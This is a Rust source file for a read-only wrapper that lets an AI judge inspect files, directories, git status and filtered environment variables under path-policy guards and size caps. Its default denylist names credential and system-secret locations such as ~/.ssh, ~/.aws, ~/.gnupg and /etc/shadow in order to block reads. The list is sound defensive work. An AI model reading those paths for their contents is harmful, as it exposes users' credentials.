use async_trait::async_trait;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fmt::{Display, Formatter};
use std::path::{Path, PathBuf};

mod environment;
pub mod file_facts;
mod git_status;
pub use git_status::GIT_INSPECTION_TIMED_OUT;
mod opened_path;

const MAX_FILE_LINES: usize = 200;
const MAX_FILE_BYTES: usize = 8 * 1024;
const MAX_DIRECTORY_ENTRIES: usize = 100;

/// Line and byte bounds for a single wrapper file inspection read, derived from
/// configured judge limits (`judge.script_inspection_lines` and
/// `judge.context_token_budget`). `max_lines: None` means no line cap (bounded
/// only by `max_bytes`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub struct FileReadBounds {
    pub max_lines: Option<usize>,
    pub max_bytes: usize,
}

impl FileReadBounds {
    /// Legacy 200-line / 8 KiB default used when a caller does not specify
    /// explicit bounds.
    pub const DEFAULT: Self = Self {
        max_lines: Some(MAX_FILE_LINES),
        max_bytes: MAX_FILE_BYTES,
    };

    /// Tighten `self` so it never exceeds `limit` in either lines or bytes.
    pub fn clamp_to(self, limit: Self) -> Self {
        let max_lines = match (self.max_lines, limit.max_lines) {
            (Some(a), Some(b)) => Some(a.min(b)),
            (Some(a), None) => Some(a),
            (None, Some(b)) => Some(b),
            (None, None) => None,
        };
        Self {
            max_lines: max_lines.filter(|lines| *lines > 0),
            max_bytes: self.max_bytes.min(limit.max_bytes).max(1),
        }
    }
}

impl Default for FileReadBounds {
    fn default() -> Self {
        Self::DEFAULT
    }
}

#[cfg(all(test, unix))]
#[path = "file_inspect_race_tests.rs"]
mod race_tests;

#[cfg(test)]
#[path = "file_inspect_canonical_tests.rs"]
mod canonical_tests;

#[cfg(all(test, any(target_os = "macos", target_os = "linux")))]
#[path = "file_inspect_deny_case_tests.rs"]
mod deny_case_tests;

#[cfg(all(test, unix))]
#[derive(Debug)]
struct ReadPathGate {
    checked: std::sync::mpsc::SyncSender<()>,
    resume: std::sync::Mutex<std::sync::mpsc::Receiver<()>>,
}

#[cfg(all(test, unix))]
impl ReadPathGate {
    fn wait(&self) {
        self.checked.send(()).expect("race fixture observer");
        self.resume
            .lock()
            .unwrap()
            .recv_timeout(std::time::Duration::from_secs(5))
            .expect("bounded race fixture release");
    }
}

/// Read-only judge tool request surface supported by the wrapper.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum JudgeToolRequest {
    ReadFile { path: String },
    ListDirectory { path: String },
}

impl JudgeToolRequest {
    /// Return the file-system path carried by this read-only request.
    pub fn path(&self) -> &str {
        match self {
            Self::ReadFile { path } | Self::ListDirectory { path } => path,
        }
    }
}

/// Text response returned by file-inspection and context-listing RPCs.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct JudgeToolResponse {
    pub content: String,
    /// A file read: whether the 200-line/8 KiB cap cut the file. `None` is a
    /// listing, or a reply from an older or remote `mw-wrapper` without the
    /// field: completeness unknown, never "complete".
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub truncated: Option<bool>,
    /// A file read: the file's full size in bytes, when known.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub total_bytes: Option<u64>,
}

impl JudgeToolResponse {
    /// A listing or other text reply that isn't a file read.
    pub fn text(content: impl Into<String>) -> Self {
        Self {
            content: content.into(),
            ..Self::default()
        }
    }

    /// A file read: the text shown, whether the cap cut it, and its size.
    pub fn file(content: String, truncated: bool, total_bytes: Option<u64>) -> Self {
        Self {
            content,
            truncated: Some(truncated),
            total_bytes,
        }
    }
}

/// Allowlisted environment context. The wrapper projects both RPC directions;
/// callers may apply additional configured redaction before prompts or logs.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct EnvVarsResponse {
    #[serde(
        serialize_with = "serialize_environment",
        deserialize_with = "deserialize_environment"
    )]
    vars: Vec<(String, String)>,
}

impl EnvVarsResponse {
    /// Construct a response that satisfies the wrapper environment contract.
    pub fn projected(vars: impl IntoIterator<Item = (String, String)>) -> Self {
        Self {
            vars: environment::project(vars),
        }
    }

    /// Borrow the projected environment pairs without exposing a mutable escape hatch.
    pub fn as_pairs(&self) -> &[(String, String)] {
        &self.vars
    }

    /// Consume the response and return its already-projected environment pairs.
    pub fn into_pairs(self) -> Vec<(String, String)> {
        self.vars
    }
}

fn serialize_environment<S>(vars: &[(String, String)], serializer: S) -> Result<S::Ok, S::Error>
where
    S: serde::Serializer,
{
    environment::project(vars.iter().cloned()).serialize(serializer)
}

fn deserialize_environment<'de, D>(deserializer: D) -> Result<Vec<(String, String)>, D::Error>
where
    D: serde::Deserializer<'de>,
{
    let vars = Vec::<(String, String)>::deserialize(deserializer)?;
    Ok(environment::project(vars))
}

/// Public wrapper configuration used by local and remote transports.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct WrapperConfig {
    pub workspace_root: Option<PathBuf>,
    pub blocked_prefixes: Vec<String>,
}

impl Default for WrapperConfig {
    fn default() -> Self {
        Self {
            workspace_root: None,
            blocked_prefixes: default_blocked_prefixes(),
        }
    }
}

impl WrapperConfig {
    /// Build a wrapper config rooted at a workspace directory.
    pub fn for_workspace(workspace_root: impl Into<PathBuf>) -> Self {
        Self {
            workspace_root: Some(workspace_root.into()),
            ..Self::default()
        }
    }

    /// Replace the blocked-prefix policy. Use an empty vec only for explicit allow-all tests.
    pub fn with_blocked_prefixes(mut self, blocked_prefixes: Vec<String>) -> Self {
        self.blocked_prefixes = blocked_prefixes;
        self
    }

    /// Use judge-config prefixes when supplied, otherwise keep the wrapper defaults.
    pub fn from_judge_blocked_prefixes(blocked_prefixes: &[String]) -> Self {
        if blocked_prefixes.is_empty() {
            Self::default()
        } else {
            Self::default().with_blocked_prefixes(blocked_prefixes.to_vec())
        }
    }
}

/// Access failures are deliberately generic about transport internals and file contents.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum WrapperAccessError {
    BlockedPrefix {
        path: String,
        prefix: String,
    },
    Transport(String),
    /// A local file-system access failed. The [`std::io::ErrorKind`] is kept
    /// so a caller can name the cause (missing, denied, not a file) without
    /// parsing the message; `message` is the text these failures carried as
    /// `Transport` before this variant existed, so operator-visible output is
    /// unchanged.
    Io {
        kind: std::io::ErrorKind,
        message: String,
    },
    /// The judge file guard's note that a named file outside the root is not
    /// read ahead but readable on request. Only the guard makes it, and it
    /// never crosses a transport, so no file name, refusal text or peer can
    /// pose as it.
    ReadableOnRequest(String),
}

impl WrapperAccessError {
    /// A local file-system failure, keeping the kind and the step's wording.
    pub fn io(step: &str, error: std::io::Error) -> Self {
        Self::Io {
            kind: error.kind(),
            message: format!("{step}: {error}"),
        }
    }

    /// The [`std::io::ErrorKind`] a local file-system access failed with, when
    /// the wrapper kept it. Errors that crossed a transport boundary carry
    /// none.
    pub fn io_kind(&self) -> Option<std::io::ErrorKind> {
        match self {
            Self::Io { kind, .. } => Some(*kind),
            Self::BlockedPrefix { .. } | Self::Transport(_) | Self::ReadableOnRequest(_) => None,
        }
    }
}

impl Display for WrapperAccessError {
    fn fmt(&self, formatter: &mut Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::BlockedPrefix { path, prefix } => {
                write!(formatter, "path {path} is blocked by prefix {prefix}")
            }
            Self::Transport(message)
            | Self::Io { message, .. }
            | Self::ReadableOnRequest(message) => formatter.write_str(message),
        }
    }
}

impl std::error::Error for WrapperAccessError {}

/// Read-only wrapper RPC contract used by judge tools and context sinks.
#[async_trait]
pub trait WrapperClient: Send + Sync {
    /// Policy only: preserve the original request and do not confer a cached
    /// grant. Unknown/generic/remote implementations retain raw-path policy.
    async fn preflight_judge_request(
        &self,
        request: &JudgeToolRequest,
        _workspace_hint: Option<&Path>,
        judge_blocked_prefixes: &[String],
    ) -> Result<(), WrapperAccessError> {
        enforce_not_blocked_async(request.path(), judge_blocked_prefixes).await
    }

    async fn read_file(&self, path: &str) -> Result<JudgeToolResponse, WrapperAccessError>;
    /// [`Self::read_file`] honoring caller-supplied bounds (`max_lines`,
    /// `max_bytes`). Implementations that do not override this fall back to
    /// [`Self::read_file`].
    async fn read_file_bounded(
        &self,
        path: &str,
        _bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_file(path).await
    }
    /// [`Self::read_file`] for a named judge-context consumer, so an
    /// unavailable read is counted under its kind
    /// (`JudgeContextCounts::unavailable_by_cause`). The judge file guard
    /// records the kind; every other wrapper simply reads. The judge's own
    /// tools call [`Self::read_file`] and count as `tool`.
    async fn read_file_as(
        &self,
        _kind: mw_core::judge_observation::JudgeUnavailableKind,
        path: &str,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_file(path).await
    }
    /// Internal read of an already-authorized canonical spelling. Transports
    /// without an opened-object guarantee must not fall back to `read_file`.
    async fn read_file_canonical(
        &self,
        _path: &str,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        Err(WrapperAccessError::Transport(
            "canonical file inspection is unavailable".into(),
        ))
    }
    /// [`Self::read_file_canonical`] honoring caller-supplied bounds.
    async fn read_file_canonical_bounded(
        &self,
        path: &str,
        _bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_file_canonical(path).await
    }
    /// A file the judged command executes, from the judge's per-call array, at
    /// an already-authorized canonical spelling, read whole up to `max_bytes`
    /// (no line cap) through the same guarded open as
    /// [`Self::read_file_canonical`]. For executed array entries only; the
    /// judge's own reads keep the bounded projection. Transports without
    /// an opened-object guarantee have none, and the caller keeps its bounded
    /// read.
    async fn read_executed_file_canonical(
        &self,
        _path: &str,
        _max_bytes: usize,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        Err(WrapperAccessError::Transport(
            "whole executed-file inspection is unavailable".into(),
        ))
    }
    /// The agent's own file in a shared temporary folder, at an
    /// already-authorized canonical spelling: the same guarded open as
    /// [`Self::read_file_canonical`], and the opened file must be a regular
    /// file of this process's effective user with one link. Transports without
    /// that guarantee have none.
    async fn read_own_temp_file_canonical(
        &self,
        _path: &str,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        Err(WrapperAccessError::Transport(
            "own temporary file inspection is unavailable".into(),
        ))
    }
    /// [`Self::read_own_temp_file_canonical`] honoring caller-supplied bounds.
    async fn read_own_temp_file_canonical_bounded(
        &self,
        path: &str,
        _bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_own_temp_file_canonical(path).await
    }
    /// Facts about an already-authorized canonical file the judge cannot be
    /// shown as text: its kind, size, modification time, ownership flags and,
    /// for a recognised program only, its SHA-256. Never its content; never
    /// executed. Transports without an opened-object guarantee have none, and
    /// the caller keeps its `not_text` refusal.
    async fn file_facts_canonical(
        &self,
        _path: &str,
    ) -> Result<file_facts::FileFacts, WrapperAccessError> {
        Err(WrapperAccessError::Transport(
            "file facts are unavailable".into(),
        ))
    }
    async fn list_directory(&self, path: &str) -> Result<JudgeToolResponse, WrapperAccessError>;
    async fn get_workspace_listing(&self) -> Result<JudgeToolResponse, WrapperAccessError>;
    async fn get_git_status(&self) -> Result<JudgeToolResponse, WrapperAccessError>;
    async fn get_env_vars(&self) -> Result<EnvVarsResponse, WrapperAccessError>;
}

/// In-process wrapper for tests and local operation.
#[derive(Debug, Clone, Default)]
pub struct LoopbackWrapper {
    pub(crate) config: WrapperConfig,
    files: HashMap<String, String>,
    directories: HashMap<String, Vec<String>>,
    git_status: Option<String>,
    env_vars: BTreeMap<String, String>,
    #[cfg(all(test, unix))]
    read_path_gate: Option<std::sync::Arc<ReadPathGate>>,
    #[cfg(all(test, unix))]
    opened_path_gate: Option<std::sync::Arc<ReadPathGate>>,
}

impl LoopbackWrapper {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn with_config(config: WrapperConfig) -> Self {
        Self {
            config,
            ..Self::default()
        }
    }

    pub fn with_file(mut self, path: impl Into<String>, content: impl Into<String>) -> Self {
        self.files.insert(path.into(), content.into());
        self
    }

    pub fn with_directory(mut self, path: impl Into<String>, entries: Vec<String>) -> Self {
        self.directories.insert(path.into(), entries);
        self
    }

    pub fn with_git_status(mut self, status: impl Into<String>) -> Self {
        self.git_status = Some(status.into());
        self
    }

    pub fn with_env_vars(mut self, vars: BTreeMap<String, String>) -> Self {
        self.env_vars = vars;
        self
    }

    pub(crate) fn public_config(&self) -> WrapperConfig {
        self.config.clone()
    }

    fn filesystem_candidate_path(&self, requested: &Path) -> PathBuf {
        if requested.is_relative()
            && let Some(root) = &self.config.workspace_root
        {
            return root.join(requested);
        }
        requested.to_path_buf()
    }

    fn request_policy_path(&self, path: &str) -> PathBuf {
        PathBuf::from(path)
    }

    fn policy_candidate_path(&self, requested: &Path) -> Result<PathBuf, WrapperAccessError> {
        self.absolute_policy_path(self.filesystem_candidate_path(requested))
    }

    fn absolute_policy_path(&self, candidate: PathBuf) -> Result<PathBuf, WrapperAccessError> {
        if candidate.is_relative() && !self.config.blocked_prefixes.is_empty() {
            return std::env::current_dir()
                .map(|current_dir| current_dir.join(candidate))
                .map_err(|_| {
                    WrapperAccessError::Transport(
                        "cannot resolve relative path for blocked-prefix policy".into(),
                    )
                });
        }
        Ok(candidate)
    }

    async fn inspect_filesystem(
        &self,
        candidate: PathBuf,
        directory: bool,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.inspect_filesystem_with_bounds(candidate, directory, FileReadBounds::DEFAULT)
            .await
    }

    async fn inspect_filesystem_with_bounds(
        &self,
        candidate: PathBuf,
        directory: bool,
        bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        let prefixes = self.config.blocked_prefixes.clone();
        #[cfg(all(test, unix))]
        let gate = self.read_path_gate.clone();
        #[cfg(all(test, unix))]
        let opened_gate = self.opened_path_gate.clone();
        tokio::task::spawn_blocking(move || {
            // All filesystem resolution, including policy preflight, belongs
            // on the blocking pool. Never round-trip paths through UTF-8.
            enforce_not_blocked_path(&candidate, &prefixes)?;
            let canonical = std::fs::canonicalize(&candidate)
                .map_err(|error| WrapperAccessError::io("path unavailable", error))?;
            enforce_not_blocked_path(&canonical, &prefixes)?;
            #[cfg(all(test, unix))]
            if let Some(gate) = gate {
                gate.wait();
            }
            let file = opened_path::open(&canonical, directory)
                .map_err(|error| WrapperAccessError::io("path open failed", error))?;
            #[cfg(all(test, unix))]
            if let Some(gate) = opened_gate {
                gate.wait();
            }
            if directory {
                let names =
                    opened_path::directory_names(file, &canonical, MAX_DIRECTORY_ENTRIES)
                        .map_err(|error| WrapperAccessError::io("directory read failed", error))?;
                Ok(JudgeToolResponse::text(names.join("\n")))
            } else {
                capped_opened_file_with(file, bounds)
                    .map_err(|error| WrapperAccessError::io("file read failed", error))
            }
        })
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("file inspection failed: {error}"))
        })?
    }

    fn memory_file(&self, path: &str) -> Option<&String> {
        self.files
            .get(path)
            .or_else(|| self.files.get(&normalize_prefix(path)))
    }

    fn memory_directory(&self, path: &str) -> Option<Vec<String>> {
        self.directories
            .get(path)
            .cloned()
            .or_else(|| self.directories.get(&normalize_prefix(path)).cloned())
            .or_else(|| derive_directory_entries(path, &self.files))
    }
}

#[async_trait]
impl WrapperClient for LoopbackWrapper {
    async fn read_file(&self, path: &str) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_file_bounded(path, FileReadBounds::DEFAULT).await
    }

    async fn read_file_bounded(
        &self,
        path: &str,
        bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        enforce_not_blocked_candidate_async(
            &self.request_policy_path(path),
            &self.config.blocked_prefixes,
        )
        .await?;
        let candidate = self.policy_candidate_path(Path::new(path))?;
        enforce_not_blocked_candidate_async(&candidate, &self.config.blocked_prefixes).await?;
        if let Some(content) = self.memory_file(path) {
            return Ok(capped_memory_file_with(content, bounds));
        }

        self.inspect_filesystem_with_bounds(
            self.filesystem_candidate_path(Path::new(path)),
            false,
            bounds,
        )
        .await
    }

    #[cfg(unix)]
    async fn read_file_canonical(
        &self,
        path: &str,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_file_canonical_bounded(path, FileReadBounds::DEFAULT)
            .await
    }

    #[cfg(unix)]
    async fn read_file_canonical_bounded(
        &self,
        path: &str,
        bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        let canonical = PathBuf::from(path);
        if !canonical.is_absolute()
            || path.contains('\0')
            || canonical.components().any(|part| {
                matches!(
                    part,
                    std::path::Component::CurDir | std::path::Component::ParentDir
                )
            })
            || canonical.components().collect::<PathBuf>().as_os_str() != canonical.as_os_str()
        {
            return Err(WrapperAccessError::Transport(
                "canonical file inspection requires an unambiguous absolute path".into(),
            ));
        }
        let prefixes = self.config.blocked_prefixes.clone();
        #[cfg(all(test, unix))]
        let gate = self.read_path_gate.clone();
        #[cfg(all(test, unix))]
        let opened_gate = self.opened_path_gate.clone();
        tokio::task::spawn_blocking(move || {
            // The guard authorized this exact spelling. Re-resolving it could
            // follow a replacement link outside that grant. Resolve policy
            // prefixes only; never canonicalize the requested path again.
            enforce_not_blocked_canonical_path(&canonical, &prefixes)?;
            #[cfg(all(test, unix))]
            if let Some(gate) = gate {
                gate.wait();
            }
            let file = opened_path::open(&canonical, false).map_err(|error| {
                WrapperAccessError::Transport(format!("path open failed: {error}"))
            })?;
            #[cfg(all(test, unix))]
            if let Some(gate) = opened_gate {
                gate.wait();
            }
            if !file.metadata().is_ok_and(|metadata| metadata.is_file()) {
                return Err(WrapperAccessError::Transport(
                    "canonical file inspection requires a regular file".into(),
                ));
            }
            capped_opened_file_with(file, bounds).map_err(|error| {
                WrapperAccessError::Transport(format!("file read failed: {error}"))
            })
        })
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("file inspection failed: {error}"))
        })?
    }

    /// The guarded open of `read_file_canonical` (no re-resolve, final
    /// component never followed, a regular file only, blocked prefixes on the
    /// exact spelling), read whole up to `max_bytes`.
    #[cfg(unix)]
    async fn read_executed_file_canonical(
        &self,
        path: &str,
        max_bytes: usize,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        let canonical = PathBuf::from(path);
        if !canonical.is_absolute()
            || path.contains('\0')
            || canonical.components().any(|part| {
                matches!(
                    part,
                    std::path::Component::CurDir | std::path::Component::ParentDir
                )
            })
            || canonical.components().collect::<PathBuf>().as_os_str() != canonical.as_os_str()
        {
            return Err(WrapperAccessError::Transport(
                "canonical file inspection requires an unambiguous absolute path".into(),
            ));
        }
        let prefixes = self.config.blocked_prefixes.clone();
        tokio::task::spawn_blocking(move || {
            enforce_not_blocked_canonical_path(&canonical, &prefixes)?;
            let file = opened_path::open(&canonical, false).map_err(|error| {
                WrapperAccessError::Transport(format!("path open failed: {error}"))
            })?;
            if !file.metadata().is_ok_and(|metadata| metadata.is_file()) {
                return Err(WrapperAccessError::Transport(
                    "canonical file inspection requires a regular file".into(),
                ));
            }
            whole_opened_file(file, max_bytes).map_err(|error| {
                WrapperAccessError::Transport(format!("file read failed: {error}"))
            })
        })
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("file inspection failed: {error}"))
        })?
    }

    /// The guarded open of `read_file_canonical` (no re-resolve, non-blocking,
    /// final component never followed), then the opened file itself must be
    /// this effective user's regular file with one link. Windows has no
    /// ownership model here yet and keeps the trait's "unavailable".
    #[cfg(unix)]
    async fn read_own_temp_file_canonical(
        &self,
        path: &str,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_own_temp_file_canonical_bounded(path, FileReadBounds::DEFAULT)
            .await
    }

    #[cfg(unix)]
    async fn read_own_temp_file_canonical_bounded(
        &self,
        path: &str,
        bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        let canonical = unambiguous_absolute(path).ok_or_else(|| {
            WrapperAccessError::Transport(
                "own temporary file inspection requires an unambiguous absolute path".into(),
            )
        })?;
        let prefixes = self.config.blocked_prefixes.clone();
        tokio::task::spawn_blocking(move || {
            enforce_not_blocked_canonical_path(&canonical, &prefixes)?;
            let file = opened_path::open(&canonical, false).map_err(|error| {
                WrapperAccessError::Transport(format!("path open failed: {error}"))
            })?;
            let metadata = file.metadata().map_err(|error| {
                WrapperAccessError::Transport(format!("file metadata failed: {error}"))
            })?;
            own_file_check(&metadata, rustix::process::geteuid().as_raw())?;
            capped_opened_file_with(file, bounds).map_err(|error| {
                WrapperAccessError::Transport(format!("file read failed: {error}"))
            })
        })
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("file inspection failed: {error}"))
        })?
    }

    /// The same guarded open as `read_file_canonical` (blocked prefixes, no
    /// re-resolve, a regular file), then facts from that open file. Windows ACL
    /// ownership is not modelled yet (13-14), so Windows keeps the trait's
    /// "unavailable".
    #[cfg(unix)]
    async fn file_facts_canonical(
        &self,
        path: &str,
    ) -> Result<file_facts::FileFacts, WrapperAccessError> {
        let canonical = unambiguous_absolute(path).ok_or_else(|| {
            WrapperAccessError::Transport("file facts require an unambiguous absolute path".into())
        })?;
        let prefixes = self.config.blocked_prefixes.clone();
        tokio::task::spawn_blocking(move || {
            enforce_not_blocked_canonical_path(&canonical, &prefixes)?;
            let file = opened_path::open(&canonical, false).map_err(|error| {
                WrapperAccessError::Transport(format!("path open failed: {error}"))
            })?;
            file_facts::facts_from_open_file(&file, &canonical).map_err(|error| {
                WrapperAccessError::Transport(format!("file facts failed: {error}"))
            })
        })
        .await
        .map_err(|error| WrapperAccessError::Transport(format!("file facts failed: {error}")))?
    }

    async fn list_directory(&self, path: &str) -> Result<JudgeToolResponse, WrapperAccessError> {
        enforce_not_blocked_candidate_async(
            &self.request_policy_path(path),
            &self.config.blocked_prefixes,
        )
        .await?;
        let candidate = self.policy_candidate_path(Path::new(path))?;
        enforce_not_blocked_candidate_async(&candidate, &self.config.blocked_prefixes).await?;
        if let Some(entries) = self.memory_directory(path) {
            return Ok(JudgeToolResponse::text(
                entries
                    .into_iter()
                    .take(MAX_DIRECTORY_ENTRIES)
                    .collect::<Vec<_>>()
                    .join("\n"),
            ));
        }

        self.inspect_filesystem(self.filesystem_candidate_path(Path::new(path)), true)
            .await
    }

    async fn get_workspace_listing(&self) -> Result<JudgeToolResponse, WrapperAccessError> {
        if let Some(root) = &self.config.workspace_root {
            let policy_root = self.absolute_policy_path(root.clone())?;
            enforce_not_blocked_candidate_async(&policy_root, &self.config.blocked_prefixes)
                .await?;
            if let Some(root_string) = root.to_str()
                && let Some(entries) = self.memory_directory(root_string)
            {
                enforce_not_blocked_async(root_string, &self.config.blocked_prefixes).await?;
                return Ok(JudgeToolResponse::text(
                    entries
                        .into_iter()
                        .take(MAX_DIRECTORY_ENTRIES)
                        .collect::<Vec<_>>()
                        .join("\n"),
                ));
            }
            return self.inspect_filesystem(root.clone(), true).await;
        }

        let keys = self
            .files
            .keys()
            .take(MAX_DIRECTORY_ENTRIES)
            .cloned()
            .collect::<Vec<_>>();
        for key in &keys {
            enforce_not_blocked_async(key, &self.config.blocked_prefixes).await?;
            let candidate = self.policy_candidate_path(Path::new(key))?;
            enforce_not_blocked_candidate_async(&candidate, &self.config.blocked_prefixes).await?;
        }
        Ok(JudgeToolResponse::text(keys.join("\n")))
    }

    async fn get_git_status(&self) -> Result<JudgeToolResponse, WrapperAccessError> {
        if let Some(status) = &self.git_status {
            return Ok(JudgeToolResponse::text(status.clone()));
        }

        let Some(root) = &self.config.workspace_root else {
            return Err(WrapperAccessError::Transport(
                "loopback git status not configured".into(),
            ));
        };
        git_status::inspect(root.clone(), self.config.blocked_prefixes.clone()).await
    }

    async fn get_env_vars(&self) -> Result<EnvVarsResponse, WrapperAccessError> {
        Ok(EnvVarsResponse::projected(
            self.env_vars
                .iter()
                .map(|(key, value)| (key.clone(), value.clone())),
        ))
    }
}

/// Default file-inspection denylist for secrets and sensitive virtual filesystems.
pub fn default_blocked_prefixes() -> Vec<String> {
    let mut prefixes = ["~/.ssh", "~/.aws", "~/.gnupg"]
        .into_iter()
        .map(str::to_string)
        .collect::<Vec<_>>();

    prefixes.extend(["/etc/shadow", "/proc/"].into_iter().map(str::to_string));

    // Keep Windows credential roots as environment-relative templates so
    // status/config output never discloses the wrapper user's profile path.

    prefixes
}

pub fn blocked_prefix_match(path: &str, blocked_prefixes: &[String]) -> Option<String> {
    blocked_prefix_match_path(Path::new(path), blocked_prefixes)
}

/// Filesystem-backed policy preflight without blocking the async executor.
pub async fn blocked_prefix_match_async(
    path: &str,
    blocked_prefixes: &[String],
) -> Result<Option<String>, WrapperAccessError> {
    let path = PathBuf::from(path);
    let prefixes = blocked_prefixes.to_vec();
    tokio::task::spawn_blocking(move || blocked_prefix_match_path(&path, &prefixes))
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("path policy check failed: {error}"))
        })
}

fn blocked_prefix_match_path(path: &Path, blocked_prefixes: &[String]) -> Option<String> {
    let mut candidates = native_path_candidates(path);
    if let Ok(canonical) = std::fs::canonicalize(path) {
        candidates.insert(0, canonical);
    }
    blocked_prefix_match_candidates(&candidates, blocked_prefixes)
}

fn blocked_prefix_match_candidates(
    candidates: &[PathBuf],
    blocked_prefixes: &[String],
) -> Option<String> {
    blocked_prefixes.iter().find_map(|prefix| {
        let mut prefixes = native_path_candidates(Path::new(prefix));
        // A configured alias must protect the same target when addressed by
        // its real name. Retain lexical candidates for missing prefixes too.
        let canonical_prefixes = prefixes
            .iter()
            .filter_map(|prefix| std::fs::canonicalize(prefix).ok())
            .collect::<Vec<_>>();
        prefixes.extend(canonical_prefixes);
        candidates
            .iter()
            .any(|candidate| {
                prefixes.iter().any(|prefix| {
                    !prefix.as_os_str().is_empty()
                        && mw_core::credential_paths::deny_starts_with(candidate, prefix)
                })
            })
            .then(|| prefix.clone())
    })
}

pub(crate) async fn enforce_not_blocked_async(
    path: &str,
    blocked_prefixes: &[String],
) -> Result<(), WrapperAccessError> {
    if let Some(prefix) = blocked_prefix_match_async(path, blocked_prefixes).await? {
        Err(WrapperAccessError::BlockedPrefix {
            path: path.to_string(),
            prefix,
        })
    } else {
        Ok(())
    }
}

async fn enforce_not_blocked_candidate_async(
    path: &Path,
    blocked_prefixes: &[String],
) -> Result<(), WrapperAccessError> {
    let path = path.to_path_buf();
    let prefixes = blocked_prefixes.to_vec();
    tokio::task::spawn_blocking(move || enforce_not_blocked_path(&path, &prefixes))
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("path policy check failed: {error}"))
        })?
}

fn enforce_not_blocked_path(path: &Path, prefixes: &[String]) -> Result<(), WrapperAccessError> {
    if let Some(prefix) = blocked_prefix_match_path(path, prefixes) {
        return Err(WrapperAccessError::BlockedPrefix {
            // Lossy display is allowed for an error, never for authorization or I/O.
            path: path.to_string_lossy().into_owned(),
            prefix,
        });
    }
    Ok(())
}

#[cfg(unix)]
fn enforce_not_blocked_canonical_path(
    path: &Path,
    prefixes: &[String],
) -> Result<(), WrapperAccessError> {
    #[cfg(unix)]
    let candidates = [path.to_path_buf()];
    if let Some(prefix) = blocked_prefix_match_candidates(&candidates, prefixes) {
        return Err(WrapperAccessError::BlockedPrefix {
            path: path.to_string_lossy().into_owned(),
            prefix,
        });
    }
    Ok(())
}

fn native_path_candidates(path: &Path) -> Vec<PathBuf> {
    let mut candidates = vec![normalize_native_path(path)];
    if let Ok(rest) = path.strip_prefix("~")
        && let Some(home) = std::env::var_os("HOME")
    {
        candidates.push(normalize_native_path(&PathBuf::from(home).join(rest)));
    }
    candidates
}

fn normalize_native_path(path: &Path) -> PathBuf {
    use std::path::Component;
    let mut normalized = PathBuf::new();
    for component in path.components() {
        match component {
            Component::CurDir => {}
            Component::ParentDir => {
                if matches!(
                    normalized.components().next_back(),
                    Some(Component::Normal(_))
                ) {
                    normalized.pop();
                } else if !normalized.has_root() {
                    normalized.push(component);
                }
            }
            _ => normalized.push(component),
        }
    }
    normalized
}

fn normalize_prefix(path: &str) -> String {
    let mut parts = Vec::new();
    for segment in path.split('/') {
        match segment {
            "" | "." => continue,
            ".." => {
                let _ = parts.pop();
            }
            other => parts.push(other),
        }
    }

    if path.starts_with('/') {
        if parts.is_empty() {
            "/".into()
        } else {
            format!("/{}", parts.join("/"))
        }
    } else {
        parts.join("/")
    }
}

fn cap_file_content_with(content: &str, bounds: FileReadBounds) -> String {
    let by_lines = match bounds.max_lines {
        Some(limit) => content.lines().take(limit).collect::<Vec<_>>().join("\n"),
        None => content.lines().collect::<Vec<_>>().join("\n"),
    };
    if by_lines.len() <= bounds.max_bytes {
        return by_lines;
    }

    let mut end = bounds.max_bytes;
    while !by_lines.is_char_boundary(end) {
        end -= 1;
    }
    by_lines[..end].to_string()
}

fn cap_file_content(content: &str) -> String {
    cap_file_content_with(content, FileReadBounds::DEFAULT)
}

/// Whether [`cap_file_content_with`] drops text from `content` (more than
/// `bounds.max_lines` lines, or more than `bounds.max_bytes` once joined). The
/// final line break and CRLF normalisation don't count as a cut.
fn cap_cuts_with(content: &str, bounds: FileReadBounds) -> bool {
    let mut bytes = 0usize;
    for (index, line) in content.lines().enumerate() {
        if bounds.max_lines.is_some_and(|limit| index == limit) {
            return true;
        }
        bytes += line.len() + usize::from(index > 0);
        if bytes > bounds.max_bytes {
            return true;
        }
    }
    false
}

/// A memory fixture read: capped exactly like a file.
fn capped_memory_file_with(content: &str, bounds: FileReadBounds) -> JudgeToolResponse {
    JudgeToolResponse::file(
        cap_file_content_with(content, bounds),
        cap_cuts_with(content, bounds),
        Some(content.len() as u64),
    )
}

/// `path` as an absolute spelling with no `.`/`..` and no redundant
/// separators, or `None`: the guard authorized exactly this spelling.
#[cfg(unix)]
